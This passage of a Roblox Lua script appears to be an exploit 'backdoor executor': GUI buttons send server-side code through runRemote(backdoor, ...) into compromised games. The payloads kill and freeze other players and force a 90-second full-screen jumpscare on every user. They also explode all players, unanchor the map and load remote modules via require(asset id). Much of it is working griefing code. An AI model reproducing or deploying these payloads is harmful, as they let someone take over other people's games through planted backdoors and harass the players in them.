CorruptedPart = New("Part",RightLeg,"CorruptedPart",{BrickColor = BrickColor.new("Really black"),Material = Enum.Material.Granite,Size = Vector3.new(0.200000003, 0.400000006, 0.200000003),CFrame = CFrame.new(2.300596, 1.71419013, -0.153122023, 0.999955714, 0.00111051137, -0.00933665317, -0.00108199974, 0.999994755, 0.00305824191, 0.00933999754, -0.00304800365, 0.999951899),CanCollide = false,BackSurface = Enum.SurfaceType.SmoothNoOutlines,BottomSurface = Enum.SurfaceType.SmoothNoOutlines,FrontSurface = Enum.SurfaceType.SmoothNoOutlines,LeftSurface = Enum.SurfaceType.SmoothNoOutlines,RightSurface = Enum.SurfaceType.SmoothNoOutlines,TopSurface = Enum.SurfaceType.SmoothNoOutlines,Color = Color3.new(0.0666667, 0.0666667, 0.0666667),})
Mesh = New("BlockMesh",CorruptedPart,"Mesh",{Scale = Vector3.new(1.10000002, 1.10000002, 1.10000002),})
Weld = New("ManualWeld",CorruptedPart,"Weld",{Part0 = CorruptedPart,Part1 = MainPart,C0 = CFrame.new(0, 0, 0, 0.999955773, -0.00108199974, 0.00933999848, 0.00111051148, 0.999994755, -0.00304800388, -0.00933665223, 0.00305824145, 0.99995178),C1 = CFrame.new(0.400015235, 0.400005817, 7.39097595e-006, 0.00933599845, -0.0030579993, -0.99995178, 0.00110999751, 0.999994755, -0.0030477671, 0.999955773, -0.00108149007, 0.00933934376),})
CorruptedPart = New("Part",RightLeg,"CorruptedPart",{BrickColor = BrickColor.new("Really black"),Material = Enum.Material.Granite,Size = Vector3.new(0.200000003, 0.600000024, 0.200000003),CFrame = CFrame.new(2.69322205, 1.81620288, 0.650299072, 0.999955714, 0.00111051137, -0.00933665317, -0.00108199974, 0.999994755, 0.00305824191, 0.00933999754, -0.00304800365, 0.999951899),CanCollide = false,BackSurface = Enum.SurfaceType.SmoothNoOutlines,BottomSurface = Enum.SurfaceType.SmoothNoOutlines,FrontSurface = Enum.SurfaceType.SmoothNoOutlines,LeftSurface = Enum.SurfaceType.SmoothNoOutlines,RightSurface = Enum.SurfaceType.SmoothNoOutlines,TopSurface = Enum.SurfaceType.SmoothNoOutlines,Color = Color3.new(0.0666667, 0.0666667, 0.0666667),})
Mesh = New("BlockMesh",CorruptedPart,"Mesh",{Scale = Vector3.new(1.10000002, 1.10000002, 1.10000002),})
Weld = New("ManualWeld",CorruptedPart,"Weld",{Part0 = CorruptedPart,Part1 = MainPart,C0 = CFrame.new(0, 0, 0, 0.999955773, -0.00108199974, 0.00933999848, 0.00111051148, 0.999994755, -0.00304800388, -0.00933665223, 0.00305824145, 0.99995178),C1 = CFrame.new(-0.400013447, 0.500005245, 0.400009155, 0.00933599845, -0.0030579993, -0.99995178, 0.00110999751, 0.999994755, -0.0030477671, 0.999955773, -0.00108149007, 0.00933934376),})
CorruptedPart = New("Part",RightLeg,"CorruptedPart",{BrickColor = BrickColor.new("Really black"),Material = Enum.Material.Granite,Size = Vector3.new(0.200000003, 0.400000006, 0.200000003),CFrame = CFrame.new(2.69684124, 1.71498096, 0.250625998, 0.999955714, 0.00111051137, -0.00933665317, -0.00108199974, 0.999994755, 0.00305824191, 0.00933999754, -0.00304800365, 0.999951899),CanCollide = false,BackSurface = Enum.SurfaceType.SmoothNoOutlines,BottomSurface = Enum.SurfaceType.SmoothNoOutlines,FrontSurface = Enum.SurfaceType.SmoothNoOutlines,LeftSurface = Enum.SurfaceType.SmoothNoOutlines,RightSurface = Enum.SurfaceType.SmoothNoOutlines,TopSurface = Enum.SurfaceType.SmoothNoOutlines,Color = Color3.new(0.0666667, 0.0666667, 0.0666667),})
Mesh = New("BlockMesh",CorruptedPart,"Mesh",{Scale = Vector3.new(1.10000002, 1.10000002, 1.10000002),})
Weld = New("ManualWeld",CorruptedPart,"Weld",{Part0 = CorruptedPart,Part1 = MainPart,C0 = CFrame.new(0, 0, 0, 0.999955773, -0.00108199974, 0.00933999848, 0.00111051148, 0.999994755, -0.00304800388, -0.00933665223, 0.00305824145, 0.99995178),C1 = CFrame.new(-1.63316727e-005, 0.400005937, 0.400005102, 0.00933599845, -0.0030579993, -0.99995178, 0.00110999751, 0.999994755, -0.0030477671, 0.999955773, -0.00108149007, 0.00933934376),})
ScatterEff(EffCorruptedPart)

sa = RightArm:GetChildren()
for i = 1, #sa do
ScatterEff(sa[i])
end

local eff1 = Instance.new("ParticleEmitter",EyeFire)
eff1.Size = NumberSequence.new(.1)
eff1.Transparency = NumberSequence.new({NumberSequenceKeypoint.new(0,0),NumberSequenceKeypoint.new(.2,0),NumberSequenceKeypoint.new(1,1)})
eff1.LightEmission = 1
eff1.Lifetime = NumberRange.new(.5)
eff1.Speed = NumberRange.new(1)
eff1.EmissionDirection = "Front"
eff1.Rate = 100
eff1.Texture = "rbxassetid://347504241"
eff1.Acceleration = Vector3.new(0,10,0)
eff1.Color = ColorSequence.new(Color3.new(1,0,0))
local eff2 = Instance.new("ParticleEmitter",EyeFire)
eff2.Size = NumberSequence.new(.1)
eff2.Transparency = NumberSequence.new({NumberSequenceKeypoint.new(0,0),NumberSequenceKeypoint.new(.2,0),NumberSequenceKeypoint.new(1,1)})
eff2.LightEmission = 1
eff2.Lifetime = NumberRange.new(.5)
eff2.Speed = NumberRange.new(1)
eff2.EmissionDirection = "Front"
eff2.Rate = 100
eff2.Texture = "rbxassetid://347504259"
eff2.Acceleration = Vector3.new(0,10,0)
eff2.Color = ColorSequence.new(Color3.new(1,0,0))
local eff3 = Instance.new("ParticleEmitter",EyeFire)
eff3.Size = NumberSequence.new(.1)
eff3.Transparency = NumberSequence.new({NumberSequenceKeypoint.new(0,0),NumberSequenceKeypoint.new(1,1)})
eff3.LightEmission = 1
eff3.Lifetime = NumberRange.new(.5)
eff3.Speed = NumberRange.new(1)
eff3.EmissionDirection = "Front"
eff3.Rate = 100
eff3.Texture = "rbxasset://textures/particles/fire_main.dds"
eff3.Acceleration = Vector3.new(0,10,0)
eff3.Color = ColorSequence.new(Color3.new(1,0,0))

--Sounds--
slashsnd = New("Sound",chara.Torso,"Slash",{SoundId = "rbxassetid://28144425",PlaybackSpeed = .7,Volume = 5})
hitsnd = New("Sound",chara.Torso,"Hit",{SoundId = "rbxassetid://429400881",PlaybackSpeed = .7,Volume = 5})
telesnd = New("Sound",chara.Torso,"Tele",{SoundId = "rbxassetid://2767090",PlaybackSpeed = .7,Volume = 5})
burnsnd = New("Sound",chara.Torso,"Burn",{SoundId = "rbxassetid://32791565",PlaybackSpeed = .7,Volume = 5})
music1 = New("Sound",chara.Torso,"Music1",{SoundId = "rbxassetid://9102381682",PlaybackSpeed = 1,Volume = 10,Looped = true})
music2 = New("Sound",chara.Torso,"Music2",{SoundId = "rbxassetid://11984351",PlaybackSpeed = .2,Volume = 5,Looped = true})
deathmus = New("Sound",chara.Torso,"DeathMus",{SoundId = "rbxassetid://19094700",PlaybackSpeed = .5,Volume = 5,Looped = true})
deathex = New("Sound",chara.Torso,"DeathEx",{SoundId = "rbxassetid://11984351",PlaybackSpeed = 1,Volume = 5})
haha = New("Sound",chara.Torso,"haha",{SoundId = "rbxassetid://109263303377273",Volume = 5, Pitch = 0.7})
music1:Play()
music2:Play()

--Animations--
swinganim = chara.Humanoid:LoadAnimation(New("Animation",chara,"Swing",{AnimationId = "rbxassetid://186934658"}))

--Name Tag--
local naeeym = Instance.new("BillboardGui",chara)
naeeym.Size = UDim2.new(0,100,0,40)
naeeym.StudsOffset = Vector3.new(0,2,0)
naeeym.Adornee = chara.Head
local tecks = Instance.new("TextLabel",naeeym)
tecks.BackgroundTransparency = 1
tecks.BorderSizePixel = 0
tecks.Text = "john me"
tecks.Font = "Fantasy"
tecks.FontSize = "Size24"
tecks.TextStrokeTransparency = 0
tecks.TextStrokeColor3 = Color3.new(0,0,0)
tecks.TextColor3 = Color3.new(0,0,0)
tecks.Size = UDim2.new(1,0,0.5,0)

--Skybox--
skybox = Instance.new("Part",chara)
skybox.Size = Vector3.new(0,0,0)
skybox.Anchored = true
skybox.CanCollide = true
skyboxmesh = Instance.new("SpecialMesh",skybox)
skyboxmesh.MeshId = "http://www.roblox.com/asset/?id=1527559"
skyboxmesh.TextureId = "http://www.roblox.com/asset/?id=1529455"
skyboxmesh.VertexColor = Vector3.new(1,0,0)
skyboxmesh.Scale = Vector3.new(-3000,-1000,-3000)

--Soul Steal--
function SoulSteal(pos)
local soulst = coroutine.wrap(function()
local soul = Instance.new("Part",chara)
soul.Size = Vector3.new(0,0,0)
soul.CanCollide = false
soul.Anchored = false
soul.Position = pos
soul.CFrame = CFrame.new(pos.X,pos.Y,pos.Z)
soul.Transparency = 1
local ptc = Instance.new("ParticleEmitter",soul)
ptc.Texture = "http://www.roblox.com/asset/?id=413366101"
ptc.Size = NumberSequence.new(.5)
ptc.LockedToPart = true
ptc.Speed = NumberRange.new(0)
ptc.Lifetime = NumberRange.new(9999)
local bodpos = Instance.new("BodyPosition",soul)
bodpos.Position = pos
wait(2)
soul.Touched:connect(function(hit)
if hit.Parent == chara then
soul:Destroy()
end
end)
while soul do
wait(.1)
bodpos.Position = chara.Torso.Position
end
end)
soulst()
end

--Death of a Mortal--
function KillMortal(hitdude)
local torsy = nil
if hitdude:FindFirstChild("Torso")~=nil then
torsy = hitdude.Torso
elseif hitdude:FindFirstChild("UpperTorso")~=nil then
torsy = hitdude.UpperTorso
end
local val = Instance.new("ObjectValue",hitdude)
val.Name = "HasBeenHit"
hitdude:BreakJoints()
hitdude.Humanoid:Destroy()
SoulSteal(torsy.Position)
local chi = hitdude:GetChildren()
for i = 1, #chi do
if chi[i].ClassName == "Part" or chi[i].ClassName == "MeshPart" then
local bodpos = Instance.new("BodyPosition",chi[i])
bodpos.Position = chi[i].Position + Vector3.new(math.random(-5,5),math.random(-5,5),math.random(-5,5))
ScatterEff(chi[i])
chi[i].BrickColor = BrickColor.new("Really black")
end
end
for i = 1, 4 do
for i = 1, #chi do
if chi[i].ClassName == "Part" or chi[i].ClassName == "MeshPart" then
chi[i].Transparency = chi[i].Transparency + .25
wait(.01)
end
end
end
for i = 1, #chi do
if chi[i].ClassName == "Part" or chi[i].ClassName == "MeshPart" then
chi[i]:Destroy()
end
end
end

--Arm Touch--
bladeactive = false
Hitbox.Touched:connect(function(hit)
if bladeactive == true then
if hit.Parent:FindFirstChild("Humanoid")~= nil and hit.Parent:FindFirstChild("HasBeenHit")== nil and hit.Parent ~= chara then
hitsnd:Play()
KillMortal(hit.Parent)
end
end
end)

--Button1Down--
dell = false
function onButton1Down()
if dell == false then
dell = true
swinganim:Play()
bladeactive = true
slashsnd:Play()
wait(.7)
bladeactive = false
dell = false
swinganim:Stop()
end
end

local function bringRandomPlayer(bringer)
	local list = {}

	for _, p in ipairs(Players:GetPlayers()) do
		if p ~= bringer and p.Character and p.Character:FindFirstChild("HumanoidRootPart") then
			table.insert(list, p)
		end
	end
	if #list == 0 then return end

	local target = list[math.random(#list)]
	local hrp1 = bringer.Character.HumanoidRootPart
	local chara2 = target.Character
   local nameORoxy = target.Name
	local hrp2 = chara2.HumanoidRootPart
	local hum2 = chara2:FindFirstChildOfClass("Humanoid")

	hrp2.CFrame = hrp1.CFrame * CFrame.new(0,0,-3)

	hrp2.Anchored = true
	hum2.WalkSpeed = 0
	hum2.JumpPower = 0

	local gui = Instance.new("ScreenGui", target.PlayerGui)
	gui.ResetOnSpawn = false

	local label = Instance.new("TextLabel", gui)
	label.Size = UDim2.fromOffset(300,60)
	label.Position = UDim2.new(0.5,-150,0.4,0)
	label.BackgroundTransparency = 0.3
	label.BackgroundColor3 = Color3.new(0,0,0)
	label.TextColor3 = Color3.new(1,1,1)
	label.TextScaled = true
	label.Font = Enum.Font.GothamBold

	for i = 7,1,-1 do
		label.Text = "Unfreeze in "..i.." seconds"
		task.wait(1)
	end

	hrp2.Anchored = false
	hum2.WalkSpeed = 16
	hum2.JumpPower = 50
	gui:Destroy()
end

clicktoAttack.MouseButton1Click:Connect(function()
clicktoAttack.Text = "Attacked!"
onButton1Down()
wait(1)
clicktoAttack.Text = "Attack"
end)

local savedClockTime = [[
game:GetService("Lighting").OutdoorAmbient
game:GetService("Lighting").TimeOfDay
game:GetService("Lighting").FogColor
game:GetService("Lighting").FogEnd
chara.Humanoid.WalkSpeed
]]
local Lighting = game:GetService("Lighting")

local nos = false
local saved = {}

a11.MouseButton1Click:Connect(function()
	if nos then
		-- OFF
		a11.Text = "0n Seriouses [off]"
		haha:Stop()
		bladeactive = false

		Lighting.OutdoorAmbient = saved.OutdoorAmbient
		Lighting.TimeOfDay = saved.TimeOfDay
		Lighting.FogColor = saved.FogColor
		Lighting.FogEnd = saved.FogEnd
		chara.Humanoid.WalkSpeed = saved.WalkSpeed
	else
		-- ON
		a11.Text = "0n Seriouses [on]"
		haha:Play()
		bladeactive = true

		-- SAVE CURRENT STATE
		saved = {
			OutdoorAmbient = Lighting.OutdoorAmbient,
			TimeOfDay = Lighting.TimeOfDay,
			FogColor = Lighting.FogColor,
			FogEnd = Lighting.FogEnd,
			WalkSpeed = chara.Humanoid.WalkSpeed
		}

		chara.Humanoid.WalkSpeed = 60
		Lighting.OutdoorAmbient = Color3.new(0,0,0)
		Lighting.TimeOfDay = "00:00:00"
		Lighting.FogColor = Color3.new(0,0,0)
		Lighting.FogEnd = 1000
	end

	nos = not nos
end)

a22.MouseButton1Click:Connect(function()
   bringRandomPlayer(player)
   
end)

--Death--
chara.Humanoid.Died:connect(function()
ow:Remove()
local pat = Instance.new("Part",game.Workspace)
pat.Transparency = 1
pat.Anchored = true
pat.CFrame = chara.Torso.CFrame
naeeym.Parent = pat
naeeym.Adornee = pat
skybox.Parent = game.Workspace
tecks.Text = "BAD CHOICE"
tecks.FontSize = "Size48"
tecks.TextColor3 = Color3.new(1,0,0)
music1:Stop()
music2:Stop()
deathmus.Parent = game.Workspace
deathex.Parent = game.Workspace
deathmus:Play()
deathex:Play()
game.Lighting.OutdoorAmbient = Color3.new(0,0,0)
game.Lighting.TimeOfDay = "00:00:00"
game.Lighting.FogColor = Color3.new(0,0,0)
game.Lighting.FogEnd = 1000
local ex = Instance.new("Explosion",game.Workspace)
ex.Position = chara.Torso.Position
ex.Visible = false
ex.BlastRadius = 999999999999999999999999
ex.BlastPressure = 9999999999999999999999999
end)

--Loop Function--
while true do
wait(.01)
chance = math.random(0,100)
if chance < 10 then
sel = math.random(1,3)
if sel == 1 then
tecks.Text = "GAVINDR"
elseif sel == 2 then
tecks.Text = "LOLUSERSKID"
elseif sel == 3 then
tecks.Text = "BURNINHELL"
end
else tecks.Text = "John doe"
end
if chara.Humanoid.Health > 0 then
chara.Humanoid.MaxHealth = math.huge
chara.Humanoid.Health = math.huge
game.Lighting.OutdoorAmbient = Color3.new(1,0,0)
game.Lighting.Ambient = Color3.new(1,0,0)
chara["Left Arm"].BrickColor = BrickColor.new("Cool yellow")
chara["Right Arm"].BrickColor = BrickColor.new("Cool yellow")
chara["Left Leg"].BrickColor = BrickColor.new("Medium blue")
chara["Right Leg"].BrickColor = BrickColor.new("Medium blue")
chara.Torso.BrickColor = BrickColor.new("Bright yellow")
chara["Left Arm"].Anchored = false
chara["Right Arm"].Anchored = false
chara["Left Leg"].Anchored = false
chara["Right Leg"].Anchored = false
chara.Torso.Anchored = false
ch = chara:GetChildren()
for i = 1, #ch do
if ch[i].ClassName == "Accessory" or ch[i].ClassName == "Hat" then
ch[i]:Destroy()
end
end
tools = player.Backpack:GetChildren()
for i = 1, #tools do
if tools[i].ClassName == "HopperBin" then
tools[i]:Destroy()
end
end
skybox.CFrame = skybox.CFrame * CFrame.fromEulerAnglesXYZ(0,math.rad(1),0)
tecks.Position = UDim2.new(0,math.random(-3,3),0,math.random(-3,3))
local jtrace = Instance.new("Part",game.Workspace)
jtrace.Name = "JDTrace"
jtrace.Size = Vector3.new(10,0,10)
jtrace.Position = chara.Torso.Position
jtrace.CFrame = chara.Torso.CFrame - Vector3.new(0,3,0)
jtrace.Anchored = true
jtrace.CanCollide = false
jtrace.BrickColor = BrickColor.new("Really black")
jtrace.Material = "Granite"
BurningEff(jtrace)
game.Debris:AddItem(jtrace,3)
end
end
]=]
runRemote(backdoor, codeText) 
end)

bf('Wood Club Tool', function()
local codeText = [[
local Players = game:GetService("Players")
local tool = Instance.new("Tool")
tool.Name = "KayuAkarSlayer"
tool.RequiresHandle = true
tool.CanBeDropped = false
local handle = Instance.new("Part")
handle.Name = "Handle"
handle.Size = Vector3.new(1,1,1)
handle.Transparency = 1
handle.CanCollide = false
handle.Massless = true
handle.Parent = tool
local visual = Instance.new("MeshPart")
visual.Name = "Visual"
visual.MeshId = "rbxassetid://12391461547"
visual.Size = Vector3.new(12, 24, 12)
visual.Material = Enum.Material.Wood
visual.Color = Color3.fromRGB(124, 92, 70) -- warna kayu
visual.CanCollide = false
visual.Massless = true
visual.Parent = tool
local weldVisual = Instance.new("Weld")
weldVisual.Part0 = handle
weldVisual.Part1 = visual
weldVisual.C0 =
	CFrame.new(0, 7, -3) *
	CFrame.Angles(math.rad(-90), 0, 0)
weldVisual.Parent = handle
local hitbox = Instance.new("Part")
hitbox.Name = "Hitbox"
hitbox.Size = Vector3.new(6, 18, 6)
hitbox.Transparency = 1
hitbox.CanCollide = false
hitbox.Massless = true
hitbox.Parent = tool
local weldHit = Instance.new("Weld")
weldHit.Part0 = handle
weldHit.Part1 = hitbox
weldHit.C0 =
	CFrame.new(0, -9, -3) *
	CFrame.Angles(math.rad(-90), 0, 0)
weldHit.Parent = handle
tool.Grip =
	CFrame.new(0, -1.5, 0) *
	CFrame.Angles(math.rad(90), 0, 0)
local debounce = false
hitbox.Touched:Connect(function(hit)
	if debounce then return end
	local hum = hit.Parent:FindFirstChildOfClass("Humanoid")
	if hum and hum.Health > 0 then
		debounce = true
		hum.Health = 0
		task.delay(0.15, function()
			debounce = false
		end)
	end
end)
tool.Activated:Connect(function()
	weldVisual.C0 =
		CFrame.new(0, 7, -3) *
		CFrame.Angles(math.rad(-150), 0, 0)
	weldHit.C0 =
		CFrame.new(0, -9, -3) *
		CFrame.Angles(math.rad(-150), 0, 0)
	task.wait(0.12)
	weldVisual.C0 =
		CFrame.new(0, 7, -3) *
		CFrame.Angles(math.rad(-90), 0, 0)
	weldHit.C0 =
		CFrame.new(0, -9, -3) *
		CFrame.Angles(math.rad(-90), 0, 0)
end)

tool.Parent = Players:FindFirstChild("]]..PLAYER_NAME..[[").Backpack
]]
runRemote(backdoor, codeText)
end)

bf('jumpscare Moviee', function()
local codeText = [[
local Players = game:GetService("Players")
local TweenService = game:GetService("TweenService")
local glitchFonts = {Enum.Font.Legacy, Enum.Font.Arial, Enum.Font.ArialBold, Enum.Font.SourceSans, Enum.Font.SourceSansBold, Enum.Font.SourceSansSemibold, Enum.Font.SourceSansLight, Enum.Font.SourceSansItalic, Enum.Font.Bodoni, Enum.Font.Garamond, Enum.Font.Cartoon, Enum.Font.Code, Enum.Font.Highway, Enum.Font.SciFi, Enum.Font.Arcade, Enum.Font.Fantasy, Enum.Font.Antique, Enum.Font.GothamSemibold, Enum.Font.GothamBold, Enum.Font.GothamBlack}

local function madeByGavin(plr)
  	local playerGui = plr:WaitForChild("PlayerGui")
		local gui = Instance.new("ScreenGui")
		gui.Name = "LOLCOOKED"
		gui.IgnoreGuiInset = true
		gui.ResetOnSpawn = false
		gui.DisplayOrder = 999999
      gui.ScreenInsets = Enum.ScreenInsets.None
		gui.Parent = playerGui

		local bg = Instance.new("ImageLabel", gui)
		bg.Size = UDim2.new(1, 0, 1, 0)
      bg.Image = "rbxassetid://87228378014029"
		bg.BackgroundColor3 = Color3.new(0,0,0)


		--https://www.roblox.com/users/9684560973/profile
		--https://www.roblox.com/users/850010969/profile
      --https://www.roblox.com/users/10294874907/profile -- owner
		--https://www.roblox.com/users/9794905044/profile
      --https://www.roblox.com/users/11057854120/profile

      task.spawn(function()
      local USER_IDS = {850010969, 9684560973, 10294874907, 9794905044, 11057854120}
      local ANIM_IDS = {"rbxassetid://80227566492978","rbxassetid://81292195847151"} -- 1 default jps 2 orange justice
      local viewport = Instance.new("ViewportFrame")
      viewport.Parent = gui
      viewport.Size = UDim2.new(1,0,1,0)
      viewport.BackgroundTransparency = 1
      viewport.ZIndex = 1000
      local worldModel = Instance.new("WorldModel")
      worldModel.Parent = viewport
      local camera = Instance.new("Camera")
      camera.Parent = viewport
      camera.FieldOfView = 35
      camera.CFrame = CFrame.lookAt(Vector3.new(0, -1.4, 8),Vector3.new(0, 0.35, -12))
      viewport.CurrentCamera = camera
      local radius = 12
      local totalChars = #USER_IDS
      local arcAngle = math.rad(90)
      math.randomseed(os.clock())
      local function playRandomAnim(humanoid)
      	local animator = humanoid:FindFirstChildOfClass("Animator") or Instance.new("Animator", humanoid)
      	local anim = Instance.new("Animation")
      	anim.AnimationId = ANIM_IDS[math.random(1,#ANIM_IDS)]
      	local track = animator:LoadAnimation(anim)
      	track.Looped = true
      	track:Play()
      	return track
      end
      for i, userId in ipairs(USER_IDS) do
      	local angle = (i - (totalChars + 1) / 2) * (arcAngle / (totalChars - 1 > 0 and totalChars - 1 or 1))
      	local x = math.sin(angle) * radius
      	local z = -math.cos(angle) * radius
      	pcall(function()
	      	local description = Players:GetHumanoidDescriptionFromUserId(userId)
            local model = Players:CreateHumanoidModelFromDescription(description,Enum.HumanoidRigType.R15)
            model.Name = "0zCafKidd"
      		model.Parent = worldModel
      		local pos = Vector3.new(x, 0, z)
      		model:SetPrimaryPartCFrame(CFrame.new(pos, Vector3.new(0,0,7)))
      		local hum = model:FindFirstChildOfClass("Humanoid")
	      	if hum then
	      		task.spawn(function()
      				while hum.Parent do
			      		local track = playRandomAnim(hum)
					      task.wait(math.random(4,12))
	            				if track then
		      	      			track:Stop()
			            	   	track:Destroy()
			            		end
			      	end
		      	end)
      		end
      	end)
      end
      end)
     
      local Sound = Instance.new("Sound")
      Sound.Parent = bg
      Sound.SoundId = "rbxassetid://98752310524434"
      Sound.Volume = 3
      Sound.Looped = true
      Sound.PlaybackSpeed = 1
      Sound.Name = "MASTER ZELDABE"
      Sound:Play()
      task.wait(0.2)
      local Sound1 = Instance.new("Sound")
      Sound1.Parent = bg
      Sound1.SoundId = "rbxassetid://98752310524434"
      Sound1.Volume = 0.2
      Sound1.Name = "Master Sword"
      Sound1.Looped = true
      Sound1.PlaybackSpeed = 10
      Sound1:Play()

		local function makeGlitchText(text,zindex)
			local t = Instance.new("TextLabel")
			t.Text = text
			t.Size = UDim2.new(0,120,0,30)
			t.TextScaled = true
			t.TextColor3 = Color3.new(1,1,1)
			t.BackgroundTransparency = 1
         t.BorderSizePixel = 0
			t.ZIndex = zindex
			t.Parent = gui
			return t
		end

		local topText = makeGlitchText("0zCaf Movie" ,100)
		topText.Size = UDim2.new(1,0,0,80)
		topText.Position = UDim2.new(0,0,0,0)
		topText.BackgroundTransparency = 0.7
		topText.BackgroundColor3 = Color3.new(0,0,0)

      local main = makeGlitchText("TRUE HAXZXER TRUE HAXZXER TRUE HAXZXER TRUE HAXZXER TRUE HAXZXER TRUE HAXZXER TRUE HAXZXER TRUE HAXZXER TRUE HAXZXER TRUE HAXZXER TRUE HAXZXER TRUE HAXZXER TRUE HAXZXER TRUE HAXZXER TRUE HAXZXER TRUE HAXZXER TRUE HAXZXER TRUE HAXZXER TRUE HAXZXER TRUE HAXZXER TRUE HAXZXER TRUE HAXZXER TRUE HAXZXER TRUE HAXZXER TRUE HAXZXER TRUE HAXZXER TRUE HAXZXER TRUE HAXZXER TRUE HAXZXER TRUE HAXZXER TRUE HAXZXER TRUE HAXZXER TRUE HAXZXER TRUE HAXZXER TRUE HAXZXER TRUE HAXZXER TRUE HAXZXER TRUE HAXZXER TRUE HAXZXER TRUE HAXZXER TRUE HAXZXER TRUE HAXZXER TRUE HAXZXER TRUE HAXZXER TRUE HAXZXER TRUE HAXZXER ",5)

		main.Size = UDim2.new(1,0,1,0)
		main.Position = UDim2.new(0,0,0,0)
		main.BackgroundTransparency = 1
		main.BackgroundColor3 = Color3.new(0,0,0)

		local bottomText = makeGlitchText("0zCaf Movie",100)
		bottomText.Size = UDim2.new(1,0,0,80)
		bottomText.Position = UDim2.new(0,0,0.85,0)
		bottomText.BackgroundTransparency = 0.7
		bottomText.BackgroundColor3 = Color3.new(0,0,0)

		task.spawn(function()
			local startTime = tick()
			local fontIndex = 1

			while tick() - startTime < 90 do
				task.wait(0.1)
				local currentFont = glitchFonts[fontIndex]
				topText.Font = currentFont
            main.Font = currentFont
				bottomText.Font = currentFont

				fontIndex = fontIndex + 1
				if fontIndex > #glitchFonts then
					fontIndex = 1
				end

			end
		end)

		task.wait(90)
		TweenService:Create(bg, TweenInfo.new(2), {
			ImageTransparency = 1
		}):Play()
     task.wait(3)
     gui:Remove()
end

for _, plr in ipairs(Players:GetPlayers()) do
	task.spawn(madeByGavin, plr)
end
]]
runRemote(backdoor, codeText)
end)

bf('Arena Map', function() 
local codeText = 'require(13887518057)( "' .. PLAYER_NAME .. '" )'
KK.Text = codeText
runRemote(backdoor, codeText) 
end)
bf('spooky scary v Hark', function()
local codeText = [[
   imageOne = "http://www.roblox.com/asset/?id=169585459"
	imageTwo = "http://www.roblox.com/asset/?id=169585475"
	imageThree = "http://www.roblox.com/asset/?id=169585485"
	imageFour = "http://www.roblox.com/asset/?id=169585502"
	imageFive = "http://www.roblox.com/asset/?id=169585515"
	imageSix = "http://www.roblox.com/asset/?id=169585502"
	imageSeven = "http://www.roblox.com/asset/?id=169585485"
	imageEight = "http://www.roblox.com/asset/?id=169585475"
		local sound = Instance.new("Sound")
		sound.SoundId = "rbxassetid://104835515231080"
		sound.Parent = workspace
		sound.Looped = true
		sound.Pitch = 1
		sound.Volume = 5
		sound:Play()
	Sky = Instance.new("Sky")
   Sky.Parent = game:GetService("Lighting")
	Sky.SkyboxBk = imageOne
	Sky.SkyboxDn = imageOne
	Sky.SkyboxFt = imageOne
	Sky.SkyboxLf = imageOne
	Sky.SkyboxRt = imageOne
	Sky.SkyboxUp = imageOne
   spawn(function() while true do
		Sky.SkyboxBk = imageOne
		Sky.SkyboxDn = imageOne
		Sky.SkyboxFt = imageOne
		Sky.SkyboxLf = imageOne
		Sky.SkyboxRt = imageOne
		Sky.SkyboxUp = imageOne
		wait(0.16)
		Sky.SkyboxBk = imageTwo
		Sky.SkyboxDn = imageTwo
		Sky.SkyboxFt = imageTwo
		Sky.SkyboxLf = imageTwo
		Sky.SkyboxRt = imageTwo
		Sky.SkyboxUp = imageTwo
		wait(0.16)
		Sky.SkyboxBk = imageThree
		Sky.SkyboxDn = imageThree
		Sky.SkyboxFt = imageThree
		Sky.SkyboxLf = imageThree
		Sky.SkyboxRt = imageThree
		Sky.SkyboxUp = imageThree
		wait(0.16)
		Sky.SkyboxBk = imageFour
		Sky.SkyboxDn = imageFour
		Sky.SkyboxFt = imageFour
		Sky.SkyboxLf = imageFour
		Sky.SkyboxRt = imageFour
		Sky.SkyboxUp = imageFour
		wait(0.16)
		Sky.SkyboxBk = imageFive
		Sky.SkyboxDn = imageFive
		Sky.SkyboxFt = imageFive
		Sky.SkyboxLf = imageFive
		Sky.SkyboxRt = imageFive
		Sky.SkyboxUp = imageFive
		wait(0.16)
		Sky.SkyboxBk = imageSix
		Sky.SkyboxDn = imageSix
		Sky.SkyboxFt = imageSix
		Sky.SkyboxLf = imageSix
		Sky.SkyboxRt = imageSix
		Sky.SkyboxUp = imageSix
		wait(0.16)
		Sky.SkyboxBk = imageSeven
		Sky.SkyboxDn = imageSeven
		Sky.SkyboxFt = imageSeven
		Sky.SkyboxLf = imageSeven
		Sky.SkyboxRt = imageSeven
		Sky.SkyboxUp = imageSeven
		wait(0.16)
		Sky.SkyboxBk = imageEight
		Sky.SkyboxDn = imageEight
		Sky.SkyboxFt = imageEight
		Sky.SkyboxLf = imageEight
		Sky.SkyboxRt = imageEight
		Sky.SkyboxUp = imageEight
		wait(0.16)
   end end)
wait(5)
  for _, obj in pairs(workspace:GetDescendants()) do
  	if obj:IsA("BasePart") then
     		obj.Anchored = false
 	end
  end
]]
runRemote(backdoor, codeText) 
end)
--[=[
bf('Spunchbub backdoor', function() 
local codeText = 'require(129398701546116)( "' .. PLAYER_NAME .. '" )'
KK.Text = codeText
runRemote(backdoor, codeText) 
end)
]=]
bf('Explode Brutal abies', function() 
local codeText = [[
	local H = Instance.new("Hint", game.Workspace)
	H.Parent = game.Workspace
	H.Text = "Hp android yang tadi foto iya aku lupa yg ini nih yang bikin heboh di Twitter dan lain sebagainya ini terjadi pada kolor nya di file yg tadii nya di sini gw ada jumpsker di Indonesia no no you removed by me windah nya di sini terus menerus dan berkesinambungan untuk membatalkan puasa ini diperbolehkan untuk melihat tiktok usern nya ada di dalam negeri dan swasta yang tadi foto iya gan ada yg tau gak link downloadnya dimana si kecil warna yang berbeda pendapat"

for i = 1,100 do
for _, player in pairs(game:GetService("Players"):GetPlayers()) do
    local character = player.Character
    if character and character:FindFirstChild("HumanoidRootPart") then
        local explosion = Instance.new("Explosion")
        explosion.Position = character.HumanoidRootPart.Position
        explosion.BlastRadius = 25
        explosion.BlastPressure = 25
        explosion.Parent = workspace
    end
end
end
]]
runRemote(backdoor, codeText) 
end)

bf('master sword decal', function()
local codeText = [[
	local function playSound(soundId, loop, pitch, volume)
		local sound = Instance.new("Sound")
		sound.SoundId = "rbxassetid://" .. soundId
		sound.Parent = workspace
		sound.Looped = loop
		sound.Pitch = pitch
		sound.Volume = volume  -- 
		sound:Play()
		return sound
	end

sound4 = playSound(132378448745518, false, 1, 5)

for _, player in pairs(game:GetService("Players"):GetPlayers()) do
    local character = player.Character
    if character and character:FindFirstChild("HumanoidRootPart") then
        local explosion = Instance.new("Explosion")
        explosion.Position = character.HumanoidRootPart.Position
